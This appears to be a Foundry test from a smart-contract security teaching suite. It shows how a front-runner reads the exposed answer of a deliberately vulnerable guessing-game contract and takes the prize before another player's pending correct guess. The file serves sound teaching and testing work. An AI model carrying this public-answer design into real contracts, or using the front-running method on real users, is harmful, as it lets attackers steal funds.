// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { EtherShieldTest } from "./helpers/EtherShieldTest.sol";
import { GuessGameHost } from "../src/vulnerable/GuessGameHost.sol";
import { VulnerableGuessGame } from "../src/vulnerable/VulnerableGuessGame.sol";

contract GuessGameTest is EtherShieldTest {
    uint8 internal constant ANSWER = 42;
    uint256 internal constant PRIZE = 5 ether;

    function test_Exploit_PublicAnswerAllowsFrontRunnerToWinFirst() public {
        VulnerableGuessGame game = new VulnerableGuessGame{ value: PRIZE }(ANSWER);

        // Alice's correct guess is still pending. The attacker reads the answer
        // and gets a transaction included before hers.
        uint8 observedAnswer = game.winningNumber();

        vm.prank(attacker);
        game.guess(observedAnswer);

        // Alice's transaction is executed second: she is too late.
        vm.expectRevert(GuessGameHost.RoundAlreadyFinished.selector);
        vm.prank(alice);
        game.guess(ANSWER);

        assertEq(game.winner(), attacker);
        assertEq(attacker.balance, INITIAL_BALANCE + PRIZE);
        assertEq(alice.balance, INITIAL_BALANCE);
        assertEq(address(game).balance, 0);
    }
}
